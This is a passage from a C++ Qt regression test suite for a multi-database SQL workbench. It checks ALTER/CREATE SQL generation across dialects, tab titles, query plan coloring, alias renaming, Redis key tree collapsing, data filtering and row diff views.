        const QString outPath = dir.filePath(SourcePane::suggestedLocalSqlFilename(pkgBody));
        QVERIFY(srcPane.saveSourceToLocalFile(outPath));
        QFile f(outPath);
        QVERIFY(f.open(QIODevice::ReadOnly));
        QCOMPARE(QString::fromUtf8(f.readAll()), bodySql);
    }

    // 2. TablePane multi-column "复制为 SQL ALTER" across dialects (#16802)
    {
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.schema = QStringLiteral("sales");
        tbl.name = tbl.object = QStringLiteral("orders");

        quesail::TableColumn c1;
        c1.name = c1.originalName = QStringLiteral("status");
        c1.type = QStringLiteral("varchar(32)");
        c1.nullable = false;
        c1.defaultExpression = QStringLiteral("'NEW'");
        c1.comment = QStringLiteral("订单状态");

        quesail::TableColumn c2;
        c2.name = c2.originalName = QStringLiteral("remark");
        c2.type = QStringLiteral("varchar(255)");
        c2.nullable = true;

        const QVector<quesail::TableColumn> cols{c1, c2};

        const QString obSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::OceanBase, tbl, cols);
        QVERIFY(obSql.contains(QStringLiteral("ALTER TABLE `sales`.`orders` MODIFY COLUMN `status` varchar(32) NOT NULL DEFAULT 'NEW' COMMENT '订单状态';")));
        QVERIFY(obSql.contains(QStringLiteral("ALTER TABLE `sales`.`orders` MODIFY COLUMN `remark` varchar(255) NULL;")));

        const QString oraSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::Oracle, tbl, cols);
        QVERIFY(oraSql.contains(QStringLiteral("ALTER TABLE \"sales\".\"orders\" MODIFY (\"status\" varchar(32) DEFAULT 'NEW' NOT NULL);")));
        QVERIFY(oraSql.contains(QStringLiteral("ALTER TABLE \"sales\".\"orders\" MODIFY (\"remark\" varchar(255) NULL);")));

        const QString pgSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::PostgreSQL, tbl, cols);
        QVERIFY(pgSql.contains(QStringLiteral("ALTER COLUMN \"status\" TYPE varchar(32)")));
        QVERIFY(pgSql.contains(QStringLiteral("ALTER COLUMN \"remark\" TYPE varchar(255)")));

        const QString msSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::SQLServer, tbl, cols);
        QVERIFY(msSql.contains(QStringLiteral("ALTER TABLE [sales].[orders] ALTER COLUMN [status] varchar(32) NOT NULL;")));
        QVERIFY(msSql.contains(QStringLiteral("ALTER TABLE [sales].[orders] ALTER COLUMN [remark] varchar(255) NULL;")));
    }

    // 3. WorkspaceTabs connection name prefix toggle & anti-double-prefixing (#16641)
    {
        QCOMPARE(quesail::ui::WorkspaceTabs::formatTabTitleWithConnectionPrefix(
                     QStringLiteral("orders"), QStringLiteral("ProdDB"), true),
                 QStringLiteral("ProdDB · orders"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatTabTitleWithConnectionPrefix(
                     QStringLiteral("ProdDB · orders"), QStringLiteral("ProdDB"), true),
                 QStringLiteral("ProdDB · orders"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatTabTitleWithConnectionPrefix(
                     QStringLiteral("orders"), QStringLiteral("ProdDB"), false),
                 QStringLiteral("orders"));

        quesail::ui::WorkspaceTabs tabs;
        tabs.setConnectionNameResolver([](const QWidget *) { return QStringLiteral("TestEnv"); });
        auto *pane = new QWidget;
        const int idx = tabs.insertWorkspace(pane, QIcon(), QStringLiteral("users"));
        QCOMPARE(tabs.tabText(idx), QStringLiteral("users"));

        WorkspaceTabSettings settings;
        settings.showConnectionPrefix = true;
        tabs.applyPreferences(settings);
        QCOMPARE(tabs.tabText(idx), QStringLiteral("TestEnv · users"));

        settings.showConnectionPrefix = false;
        tabs.applyPreferences(settings);
        QCOMPARE(tabs.tabText(idx), QStringLiteral("users"));
    }

    // 4. EstimatedPlanView operator severity & cost semantic color coding (#16635)
    {
        quesail::EstimatedPlanNode fullScan;
        fullScan.operation = QStringLiteral("TABLE ACCESS");
        fullScan.properties.insert(QStringLiteral("Options"), QStringLiteral("FULL"));
        fullScan.totalCost = 950.0;
        QCOMPARE(EstimatedPlanView::classifyPlanNode(fullScan, 1000.0),
                 EstimatedPlanView::PlanNodeSeverity::Danger);

        quesail::EstimatedPlanNode hashJoin;
        hashJoin.operation = QStringLiteral("HASH JOIN");
        hashJoin.totalCost = 420.0;
        QCOMPARE(EstimatedPlanView::classifyPlanNode(hashJoin, 1000.0),
                 EstimatedPlanView::PlanNodeSeverity::Warning);

        quesail::EstimatedPlanNode indexScan;
        indexScan.operation = QStringLiteral("INDEX UNIQUE SCAN");
        indexScan.totalCost = 2.0;
        QCOMPARE(EstimatedPlanView::classifyPlanNode(indexScan, 1000.0),
                 EstimatedPlanView::PlanNodeSeverity::Good);

        QVERIFY(EstimatedPlanView::severityForeground(EstimatedPlanView::PlanNodeSeverity::Danger, false).isValid());
        QVERIFY(EstimatedPlanView::severityBackground(EstimatedPlanView::PlanNodeSeverity::Good, true).isValid());

        quesail::EstimatedPlan plan;
        plan.driver = quesail::DatabaseKind::Oracle;
        plan.complete = true;
        fullScan.children = {1};
        plan.nodes = {fullScan, indexScan};
        plan.roots = {0};
        EstimatedPlanView planView;
        planView.setPlan(plan);
        QVERIFY(planView.findChild<QWidget *>(QStringLiteral("estimatedPlanTree")) != nullptr);
    }

    // 5. SqlEditor F12 shortcut jumps to selected/cursor object definition (#16587)
    {
        SqlEditor editor;
        editor.setPlainText(QStringLiteral("SELECT * FROM hr.employees WHERE id = 1;"));
        QSignalSpy navSpy(&editor, &SqlEditor::objectNavigationRequested);
        QTextCursor cur = editor.textCursor();
        cur.setPosition(14);
        cur.setPosition(26, QTextCursor::KeepAnchor);
        editor.setTextCursor(cur);
        QVERIFY(editor.triggerDefinitionJump());
        QCOMPARE(navSpy.count(), 1);
        QCOMPARE(navSpy.at(0).at(0).toString(), QStringLiteral("hr"));
        QCOMPARE(navSpy.at(0).at(1).toString(), QStringLiteral("employees"));
        QCOMPARE(navSpy.at(0).at(2).toBool(), true);
    }
}

void WorkbenchRegressionTest::testSprintLBugRegressions() {
    // Bug #16806: Oracle sequence context actions include DropSource (and PostgreSQL includes DropCascade)
    {
        const auto oracleActions = quesail::baseNodeActions(
            QStringLiteral("sequence"), false, quesail::DatabaseKind::Oracle);
        QVERIFY(oracleActions.contains(quesail::NodeAction::DropSource));
        QVERIFY(oracleActions.contains(quesail::NodeAction::RenameObject));
        const auto pgActions = quesail::baseNodeActions(
            QStringLiteral("sequence"), false, quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgActions.contains(quesail::NodeAction::DropSource));
        QVERIFY(pgActions.contains(quesail::NodeAction::DropCascade));
    }

    // Bug #16690: Oracle case-insensitive identifier matching in cached query filtering and ResultModel
    {
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("COLUMN1"), QStringLiteral("AMOUNT")};
        qr.columnTypes = {QStringLiteral("VARCHAR2"), QStringLiteral("NUMBER")};
        qr.rows = {{QStringLiteral("alpha"), 10}, {QStringLiteral("beta"), 25}};
        const QVector<int> matched = quesail::filterCachedResult(
            qr, quesail::DatabaseKind::Oracle, QStringLiteral("column1 = 'alpha'"), quesail::cancellation());
        QCOMPARE(matched, QVector<int>({0}));

        ResultModel model;
        model.setResult(qr);
        model.setFilter(ResultModel::Filter{0, ResultModel::FilterOperator::Equals, QStringLiteral("ALPHA")});
        QCOMPARE(model.rowCount(), 1);
        QCOMPARE(model.data(model.index(0, 1), Qt::UserRole).toInt(), 10);
    }

    // Bug #16625: TDengine SQL INTERVAL(1m) time-window query splits & formats cleanly
    {
        const std::string tdSql =
            "SELECT _wstart AS rpt_ts, device_code, field_key, AVG(double_value) AS avg_d "
            "FROM rpasys_iot.device_realtime "
            "WHERE device_code = 'test' "
            "INTERVAL(1m) GROUP BY device_code, field_key;";
        const auto stmts = quesail::sql::splitStatements(tdSql, quesail::sql::Dialect::Tdengine);
        QCOMPARE(stmts.size(), std::size_t(1));
        const auto profile = quesail::compilerProfileFor(quesail::DatabaseKind::Tdengine, {});
        QVERIFY(profile.has_value());
        quesail::sql::compiler::FormatOptions fmtOpts;
        fmtOpts.language.extension = profile->extension;
        const auto formatted = quesail::sql::compiler::formatSql(profile->dialect, tdSql, {}, fmtOpts);
        QVERIFY(formatted.ok());
        QVERIFY(!formatted.sql.empty());
    }
}

void WorkbenchRegressionTest::testSprintMNavSearchAliasRenameDiffHtmlAndRedisCollapse() {
    // 1. NavigationPane current-DB search scope (#16648) & exact object match (#13845)
    {
        NavigationPane::SearchScope scope;
        scope.profileId = QStringLiteral("prod-pg");
        scope.database = QStringLiteral("analytics");
        scope.schema = QStringLiteral("public");

        quesail::CachedObjectName inScope{QStringLiteral("analytics"), QStringLiteral("public"),
                                          QStringLiteral("table"), QStringLiteral("ods_x"), {}, {}, {}};
        quesail::CachedObjectName otherDb{QStringLiteral("staging"), QStringLiteral("public"),
                                        QStringLiteral("table"), QStringLiteral("ods_x"), {}, {}, {}};
        quesail::CachedObjectName otherConn = inScope;
        QVERIFY(NavigationPane::matchesSearchScope(QStringLiteral("prod-pg"), inScope, scope));
        QVERIFY(!NavigationPane::matchesSearchScope(QStringLiteral("prod-pg"), otherDb, scope));
        QVERIFY(!NavigationPane::matchesSearchScope(QStringLiteral("dev-pg"), otherConn, scope));
        QVERIFY(NavigationPane::matchesSearchScope(QStringLiteral("dev-pg"), otherConn, {}));

        QVERIFY(NavigationPane::matchesExactObjectName(QStringLiteral("ods_x"), QStringLiteral("ODS_X")));
        QVERIFY(NavigationPane::matchesExactObjectName(QStringLiteral("ods_x"), QStringLiteral("=ods_x")));
        QVERIFY(!NavigationPane::matchesExactObjectName(QStringLiteral("ods_x_2022_12"), QStringLiteral("ods_x")));
        QVERIFY(!NavigationPane::matchesExactObjectName(QStringLiteral("ods_x_2022_12"), QStringLiteral("=ods_x")));
    }

    // 2. Shift+F6 table alias rename scoped strictly to current statement & qualifiers (#16790)
    {
        const QString script = QStringLiteral(
            "SELECT t.id, 't.id', o.t FROM orders t JOIN items o ON t.id = o.order_id;\n"
            "SELECT t.id FROM other t;");
        const int posOnAlias = script.indexOf(QStringLiteral("t.id"));
        const auto res = quesail::renameSqlAliasInStatement(
            script, posOnAlias, QStringLiteral("ord"), quesail::sql::Dialect::MySQL);
        QVERIFY(res.valid);
        QCOMPARE(res.oldAlias, QStringLiteral("t"));
        QCOMPARE(res.replacements, 3);
        QVERIFY(res.rewrittenSql.contains(
            QStringLiteral("SELECT ord.id, 't.id', o.t FROM orders ord JOIN items o ON ord.id = o.order_id;")));
        QVERIFY(res.rewrittenSql.contains(QStringLiteral("SELECT t.id FROM other t;")));

        SqlEditor editor;
        editor.setPlainText(script);
        QTextCursor cur = editor.textCursor();
        cur.setPosition(posOnAlias);
        editor.setTextCursor(cur);
        QVERIFY(editor.renameSqlAliasAtCursor(QStringLiteral("ord_alias")));
        QVERIFY(editor.toPlainText().contains(QStringLiteral("FROM orders ord_alias")));
        QVERIFY(editor.toPlainText().contains(QStringLiteral("SELECT t.id FROM other t;")));
    }

    // 3. SourcePane modified & added line highlights (#16654)
    {
        const QString base = QStringLiteral("CREATE PROCEDURE p()\nBEGIN\n  SELECT 1;\nEND");
        const QString changed = QStringLiteral("CREATE PROCEDURE p()\nBEGIN\n  SELECT 2;\n  SELECT 3;\nEND");
        QVERIFY(SourcePane::computeModifiedLineHighlights(base, base, false).isEmpty());
        const auto marks = SourcePane::computeModifiedLineHighlights(base, changed, false);
        QCOMPARE(marks.size(), 2);
        QCOMPARE(marks.at(0).first, 2);
        QCOMPARE(marks.at(1).first, 3);
        QVERIFY(marks.at(0).second != marks.at(1).second);
    }

    // 4. CellInspectorDrawer HTML offline preview & file export (#16780)
    {
        const QByteArray htmlBytes("<!DOCTYPE html><html><body><h1>Hi</h1></body></html>");
        QVERIFY(quesail::ui::CellInspectorDrawer::extractHtmlPreview(htmlBytes).has_value());
        QVERIFY(!quesail::ui::CellInspectorDrawer::extractHtmlPreview(QStringLiteral("plain text 123")).has_value());

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ui::CellInspectorDrawer drawer;
        drawer.inspectRow({QStringLiteral("report_html")}, {htmlBytes}, 0);
        QVERIFY(drawer.hasHtmlPreview());
        const QString outHtml = dir.filePath(QStringLiteral("report.html"));
        QVERIFY(drawer.exportCurrentValueToFile(outHtml));
        QFile f(outHtml);
        QVERIFY(f.open(QIODevice::ReadOnly));
        QCOMPARE(f.readAll(), htmlBytes);
    }

    // 5. Redis key tree single-child group collapsing (#16862)
    {
        QTreeWidget tree;
        constexpr int kPrefixRole = Qt::UserRole + 1;
        auto *a = new QTreeWidgetItem(&tree);
        a->setText(0, QStringLiteral("a:"));
        a->setData(0, kPrefixRole, QByteArray("a:"));
        a->setData(0, Qt::UserRole + 2, 1);

        auto *b = new QTreeWidgetItem(a);
        b->setText(0, QStringLiteral("b:"));
        b->setData(0, kPrefixRole, QByteArray("a:b:"));
        b->setData(0, Qt::UserRole + 2, 1);

        auto *c = new QTreeWidgetItem(b);
        c->setText(0, QStringLiteral("c:"));
        c->setData(0, kPrefixRole, QByteArray("a:b:c:"));
        c->setData(0, Qt::UserRole + 2, 1);

        auto *leaf = new QTreeWidgetItem(c);
        leaf->setText(0, QStringLiteral("leaf"));

        // Branching sibling tree x -> (y, z) must remain uncollapsed
        auto *x = new QTreeWidgetItem(&tree);
        x->setText(0, QStringLiteral("x:"));
        x->setData(0, kPrefixRole, QByteArray("x:"));
        auto *y = new QTreeWidgetItem(x);
        y->setText(0, QStringLiteral("y:"));
        y->setData(0, kPrefixRole, QByteArray("x:y:"));
        auto *z = new QTreeWidgetItem(x);
        z->setText(0, QStringLiteral("z:"));
        z->setData(0, kPrefixRole, QByteArray("x:z:"));

        QHash<QByteArray, QTreeWidgetItem *> groups;
        groups.insert("a:", a);
        groups.insert("a:b:", b);
        groups.insert("a:b:c:", c);
        groups.insert("x:", x);
        groups.insert("x:y:", y);
        groups.insert("x:z:", z);

        RedisBrowserPane::collapseSingleChildGroups(&tree, &groups);
        QCOMPARE(a->text(0), QStringLiteral("a:b:c:"));
        QCOMPARE(a->data(0, kPrefixRole).toByteArray(), QByteArray("a:b:c:"));
        QCOMPARE(a->childCount(), 1);
        QCOMPARE(a->child(0), leaf);
        QCOMPARE(groups.value("a:b:c:"), a);
        QVERIFY(!groups.contains("a:"));
        QVERIFY(!groups.contains("a:b:"));
        QCOMPARE(x->text(0), QStringLiteral("x:"));
        QCOMPARE(x->childCount(), 2);
    }
}

void WorkbenchRegressionTest::testSprintMBugRegressions() {
    // Bug #16511: DuckDB applyQuerySchema switches active catalog.schema cleanly
    {
        struct DuckDbSchemaSpy final : quesail::Database {
            QStringList executed;
            QStringList tables() override { return {}; }
            QString serverVersion() override { return {}; }
            quesail::QueryResult execute(const QString &sql, quesail::QueryLimits, const quesail::Cancellation &) override {
                executed << sql;
                quesail::QueryResult r;
                if (sql == QLatin1String("SELECT current_database()")) {
                    r.columns = {QStringLiteral("current_database()")};
                    r.rows = {{QStringLiteral("warehouse")}};
                }
                return r;
            }
        } spyDb;
        quesail::ConnectionProfile duck;
        duck.id = QStringLiteral("sprint-m-duck");
        duck.driver = quesail::DatabaseKind::DuckDb;
        duck.database = QStringLiteral("warehouse.duckdb");
        quesail::applyQuerySchema(spyDb, duck, QStringLiteral("analytics"), quesail::cancellation());
        QVERIFY(spyDb.executed.contains(QStringLiteral("SELECT current_database()")));
        QCOMPARE(spyDb.executed.last(), QStringLiteral("USE \"warehouse\".\"analytics\""));
    }

    // Bug #16627: CellInspectorDrawer maintains bounded sizeHint on huge single-line cell payloads
    {
        quesail::ui::CellInspectorDrawer drawer;
        const QString huge(512 * 1024, QLatin1Char('A'));
        drawer.inspectRow({QStringLiteral("huge_col")}, {huge}, 0);
        const QSize hint = drawer.sizeHint();
        QVERIFY(hint.width() <= 600);
        QVERIFY(hint.height() <= 600);
    }

    // Bug #16698: Table CREATE SQL generation produces deterministic independent DDL without shared flag coupling
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.kind = QStringLiteral("table");
        tbl.node.database = QStringLiteral("app");
        tbl.node.name = tbl.node.object = QStringLiteral("events");
        quesail::TableColumn c;
        c.name = QStringLiteral("id");
        c.type = QStringLiteral("bigint");
        c.nullable = false;
        c.primaryKey = 1;
        tbl.columns = {c};
        const QString sql1 = quesail::createTableSql(mysql, tbl);
        const QString sql2 = quesail::createTableSql(mysql, tbl);
        QCOMPARE(sql1, sql2);
        QVERIFY(sql1.contains(QStringLiteral("CREATE TABLE")));
    }
}

void WorkbenchRegressionTest::testSprintNFilterDefaultsInlineCommentsDdlModeHighlightAndDiff() {
    struct SettingsRestorer {
        const QVariant savedFilter = QSettings().value(QStringLiteral("dataPane/defaultFilterOperator"));
        const QVariant savedInlineComments = QSettings().value(QStringLiteral("tablePane/inlineColumnComments"));
        const QVariant savedDdlMode = QSettings().value(QStringLiteral("sqlPreview/defaultDisplayMode"));
        ~SettingsRestorer() {
            auto restore = [](const QString &key, const QVariant &val) {
                if (val.isValid())
                    QSettings().setValue(key, val);
                else
                    QSettings().remove(key);
            };
            restore(QStringLiteral("dataPane/defaultFilterOperator"), savedFilter);
            restore(QStringLiteral("tablePane/inlineColumnComments"), savedInlineComments);
            restore(QStringLiteral("sqlPreview/defaultDisplayMode"), savedDdlMode);
        }
    } settingsGuard;

    // 1. DataPane default filter operator persistence & cell-to-filter-bar linkage (#16805, #16844)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-n-filter-sqlite");
        sqlite.name = QStringLiteral("SprintNFilter");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dir.filePath(QStringLiteral("filter.sqlite"));
        {
            QFile f(sqlite.database);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        {
            auto db = quesail::connectDatabase(sqlite);
            QVERIFY(db->executeDefinition(
                QStringLiteral("CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT);"),
                {}, quesail::cancellation()).error.isEmpty());
            QVERIFY(db->executeDefinition(
                QStringLiteral("INSERT INTO items VALUES (1, 'alpha-one');"),
                {}, quesail::cancellation()).error.isEmpty());
        }

        DataPane::setDefaultFilterOperator(quesail::DataFilter::Contains);
        QCOMPARE(DataPane::defaultFilterOperator(), quesail::DataFilter::Contains);
        const auto orderedOps = DataPane::orderedFilterOperations();
        QVERIFY(!orderedOps.isEmpty());
        QCOMPARE(orderedOps.first().second, quesail::DataFilter::Contains);

        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.name = node.object = QStringLiteral("items");
        quesail::QueryService service;
        DataPane pane(sqlite, node, service, [sqlite] { return sqlite; });
        pane.requestRefresh();
        QTRY_VERIFY_WITH_TIMEOUT(pane.isLoaded(), 5000);

        QCOMPARE(pane.filterOp->itemData(1).toInt(), int(quesail::DataFilter::Contains));
        pane.linkColumnToFilterBar(1, QStringLiteral("alpha"));
        QCOMPARE(pane.filterColumn->currentData().toInt(), 1);
        QCOMPARE(static_cast<quesail::DataFilter>(pane.filterOp->currentData().toInt()),
                 quesail::DataFilter::Contains);
        QCOMPARE(pane.filterValue->text(), QStringLiteral("alpha"));
    }

    // 2. TablePane fields tab inline column name + comment display (#16691)
    {
        TableColumnModel colModel(quesail::DatabaseKind::MySQL);
        quesail::TableColumn c;
        c.name = QStringLiteral("id");
        c.type = QStringLiteral("bigint");
        c.comment = QStringLiteral("主键标识");
        colModel.resetColumns({c});
        QCOMPARE(colModel.data(colModel.index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("id"));
        colModel.setInlineComments(true);
        QCOMPARE(colModel.data(colModel.index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("id — 主键标识"));
        QCOMPARE(colModel.data(colModel.index(0, 0), Qt::EditRole).toString(), QStringLiteral("id"));

        quesail::ConnectionProfile mysql;
        mysql.id = QStringLiteral("sprint-n-tbl-mysql");
        mysql.driver = quesail::DatabaseKind::MySQL;
        mysql.database = QStringLiteral("app");
        quesail::CatalogNode tblNode;
        tblNode.kind = QStringLiteral("table");
        tblNode.database = QStringLiteral("app");
        tblNode.name = tblNode.object = QStringLiteral("orders");
        TablePane pane(mysql, tblNode, false);
        auto *inlineBtn = pane.findChild<QToolButton *>(QStringLiteral("tableInlineColumnComments"));
        QVERIFY(inlineBtn != nullptr);
        QVERIFY(inlineBtn->isCheckable());
    }

    // 3. SqlReadOnlyView DDL display mode toggle & persisted default (#16751)
    {
        SqlReadOnlyView::setDefaultDisplayMode(SqlReadOnlyView::DdlDisplayMode::Formatted);
        QCOMPARE(SqlReadOnlyView::defaultDisplayMode(), SqlReadOnlyView::DdlDisplayMode::Formatted);
        SqlReadOnlyView::setDefaultDisplayMode(SqlReadOnlyView::DdlDisplayMode::Raw);
        QCOMPARE(SqlReadOnlyView::defaultDisplayMode(), SqlReadOnlyView::DdlDisplayMode::Raw);

        auto *view = new SqlReadOnlyView;
        view->setDatabaseKind(quesail::DatabaseKind::MySQL);
        const QString rawSql = QStringLiteral("create table t(id int,name varchar(32));");
        view->setSourceSql(rawSql);
        QCOMPARE(view->displayMode(), SqlReadOnlyView::DdlDisplayMode::Raw);
        QCOMPARE(view->toPlainText(), rawSql);
        QCOMPARE(view->sourceSql(), rawSql);

        QScopedPointer<QWidget> panel(view->withActions(true));
        QVERIFY(panel->findChild<QToolButton *>(QStringLiteral("sqlPreviewRawMode")) != nullptr);
        QVERIFY(panel->findChild<QToolButton *>(QStringLiteral("formatSqlPreview")) != nullptr);
        QVERIFY(panel->findChild<QToolButton *>(QStringLiteral("sqlPreviewSetDefaultMode")) != nullptr);
    }

    // 4. Separate highlight colors for schema qualifiers and table aliases (#16599)
    {
        const QString sql = QStringLiteral(
            "SELECT u.id FROM public.users AS u JOIN sales.orders o ON u.id = o.user_id");
        struct SpanColor { int start; int len; QColor color; };
        QVector<SpanColor> spans;
        applySqlBlockColors(sql, quesail::DatabaseKind::PostgreSQL, false,
                            [&](int start, int len, const QColor &color) {
                                spans.append({start, len, color});
                            });
        auto colorForToken = [&](const QString &needle, int fromPos = 0) -> QColor {
            const int idx = sql.indexOf(needle, fromPos);
            for (const auto &s : std::as_const(spans)) {
                if (s.start == idx && s.len == needle.size())
                    return s.color;
            }
            return {};
        };
        const QColor kwColor = colorForToken(QStringLiteral("SELECT"));
        const QColor publicColor = colorForToken(QStringLiteral("public"));
        const QColor salesColor = colorForToken(QStringLiteral("sales"));
        const QColor uQualColor = colorForToken(QStringLiteral("u"), sql.indexOf(QStringLiteral("u.id")));
        const QColor uDeclColor = colorForToken(QStringLiteral("u"), sql.indexOf(QStringLiteral("AS u")) + 3);
        const QColor oDeclColor = colorForToken(QStringLiteral("o"), sql.indexOf(QStringLiteral("orders o")) + 7);
        const QColor oQualColor = colorForToken(QStringLiteral("o"), sql.indexOf(QStringLiteral("o.user_id")));
        QCOMPARE(publicColor, QColor(QStringLiteral("#7c3aed")));
        QCOMPARE(salesColor, QColor(QStringLiteral("#7c3aed")));
        QCOMPARE(uQualColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(uDeclColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(oDeclColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(oQualColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(kwColor, QColor(QStringLiteral("#315bb0")));
        QVERIFY(publicColor != uQualColor);
        QVERIFY(uQualColor != kwColor);
    }

    // 5. DataComparePane side-by-side Git-style row diff inspector (#16530)
    {
        quesail::DataCompareResult cmp;
        cmp.columns = {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("email")};
        cmp.keyColumns = {QStringLiteral("id")};

        quesail::DataRowDiff diffRow;
        diffRow.kind = quesail::DataRowDiffKind::Different;
        diffRow.keyValues = {1};
        diffRow.sourceValues = {1, QStringLiteral("Alice"), QStringLiteral("a@example.com")};
        diffRow.targetValues = {1, QStringLiteral("Alice2"), QStringLiteral("a@example.com")};
        diffRow.changedColumns = {1};

        quesail::DataRowDiff srcOnly;
        srcOnly.kind = quesail::DataRowDiffKind::OnlyInSource;
        srcOnly.keyValues = {2};
        srcOnly.sourceValues = {2, QStringLiteral("Bob"), QStringLiteral("b@example.com")};

        quesail::DataRowDiff dstOnly;
        dstOnly.kind = quesail::DataRowDiffKind::OnlyInTarget;
        dstOnly.keyValues = {3};
        dstOnly.targetValues = {3, QStringLiteral("Carol"), QStringLiteral("c@example.com")};

        cmp.diffs = {diffRow, srcOnly, dstOnly};

        const auto allFields = DataComparePane::buildRowSideBySideDiff(cmp, 0, false);
        QCOMPARE(allFields.size(), 3);
        QVERIFY(!allFields.at(0).changed);
        QVERIFY(allFields.at(1).changed);
        QCOMPARE(allFields.at(1).sourceValue, QStringLiteral("Alice"));
        QCOMPARE(allFields.at(1).targetValue, QStringLiteral("Alice2"));
        QVERIFY(!allFields.at(2).changed);

        const auto changedOnly = DataComparePane::buildRowSideBySideDiff(cmp, 0, true);
        QCOMPARE(changedOnly.size(), 1);
        QCOMPARE(changedOnly.first().column, QStringLiteral("name"));

        const auto srcFields = DataComparePane::buildRowSideBySideDiff(cmp, 1, false);
        QCOMPARE(srcFields.at(1).targetValue, QStringLiteral("—"));

        const auto dstFields = DataComparePane::buildRowSideBySideDiff(cmp, 2, false);
        QCOMPARE(dstFields.at(1).sourceValue, QStringLiteral("—"));

        QVector<quesail::ConnectionProfile> profiles;
        DataComparePane cmpPane(&profiles, [](const QString &) -> std::optional<quesail::ConnectionProfile> {
            return std::nullopt;
        });
        QVERIFY(cmpPane.findChild<QToolButton *>(QStringLiteral("toggleSideBySideDiff")) != nullptr);
        QVERIFY(cmpPane.findChild<QFrame *>(QStringLiteral("dataCompareSideBySidePanel")) != nullptr);
        auto *sideTable = cmpPane.findChild<QTableWidget *>(QStringLiteral("dataCompareSideBySideTable"));
        QVERIFY(sideTable != nullptr);
        QCOMPARE(sideTable->columnCount(), 4);
    }
}

void WorkbenchRegressionTest::testSprintNBugRegressions() {
    // Bug #16782, #16754, #16677: Filter + ORDER BY concatenation avoids duplicate columns,
    // preserves active sort state across data commits, and clears dirty flag cleanly after commit.
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-n-bug-sqlite");
        sqlite.name = QStringLiteral("SprintNBug");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dir.filePath(QStringLiteral("bug.sqlite"));
        {
            QFile f(sqlite.database);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        {
            auto db = quesail::connectDatabase(sqlite);
            QVERIFY(db->executeDefinition(
                QStringLiteral("CREATE TABLE orders (id INTEGER PRIMARY KEY, worker TEXT, note TEXT);"),
                {}, quesail::cancellation()).error.isEmpty());
            QVERIFY(db->executeDefinition(
                QStringLiteral("INSERT INTO orders VALUES (1, 'XXX-a', 'n1'), (2, 'XXX-b', 'n2'), (3, 'YYY', 'n3');"),
                {}, quesail::cancellation()).error.isEmpty());
        }

        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.name = node.object = QStringLiteral("orders");

        quesail::DataPageRequest req;
        req.node = node;
        req.pageSize = 50;
        req.filters = {
            {QStringLiteral("worker"), quesail::DataFilter::Contains, QStringLiteral("XXX")},
        };
        req.sortColumn = 0;
        req.descending = true;
        const auto pageRes = quesail::readDataPage(sqlite, req, quesail::cancellation());
        QVERIFY2(pageRes.error.isEmpty(), qPrintable(pageRes.error));
        QCOMPARE(pageRes.result.rows.size(), 2);
        QCOMPARE(pageRes.result.rows.at(0).at(0).toInt(), 2);
        QCOMPARE(pageRes.result.rows.at(1).at(0).toInt(), 1);

        // Duplicate column in explicit sort order must be rejected cleanly
        quesail::DataPageRequest dupReq = req;
        dupReq.sortColumn = -1;
        dupReq.order = {
            {QStringLiteral("id"), true},
            {QStringLiteral("id"), false},
        };
        const auto dupRes = quesail::readDataPage(sqlite, dupReq, quesail::cancellation());
        QVERIFY(!dupRes.error.isEmpty());

        quesail::QueryService service;
        DataPane pane(sqlite, node, service, [sqlite] { return sqlite; });
        pane.page.request.sortColumn = 1;
        pane.page.request.descending = true;
        pane.pending = pane.page.request;
        pane.requestRefresh();
        QTRY_VERIFY_WITH_TIMEOUT(pane.isLoaded(), 5000);
        QCOMPARE(pane.page.request.sortColumn, 1);
        QVERIFY(pane.page.request.descending);

        QVERIFY(pane.model->setData(pane.model->index(0, 2), QStringLiteral("updated"), Qt::EditRole));
        QVERIFY(pane.dirty());

        quesail::DataCommitResult commitOk;
        commitOk.updated = 1;
        (void)pane.applyCommitResult(commitOk);
        QVERIFY(!pane.dirty());
        QCOMPARE(pane.page.request.sortColumn, 1);
        QVERIFY(pane.page.request.descending);
    }

    // Bug #16800: PrestoSql uses Trino-family LIMIT pagination instead of FETCH FIRST
    {
        QVERIFY(quesail::isTrinoFamily(quesail::DatabaseKind::PrestoSql));
        QVERIFY(!quesail::usesOracleSql(quesail::DatabaseKind::PrestoSql));
    }

    // Bug #16839: Table browser integer epoch timestamp column formatting & raw tooltip
    {
        DataGridModel gridModel;
        quesail::TableDefinition def;
        quesail::TableColumn col;
        col.name = QStringLiteral("created_ts");
        col.type = QStringLiteral("bigint");
        def.columns = {col};

        quesail::DataPageResult res;
        res.schema = def;
        res.result.columns = {QStringLiteral("created_ts")};
        res.result.rows = {{QVariant(1700000000LL)}};
        gridModel.setPage(res);
        gridModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixSecondsUtc);

        const QString display = gridModel.data(gridModel.index(0, 0), Qt::DisplayRole).toString();
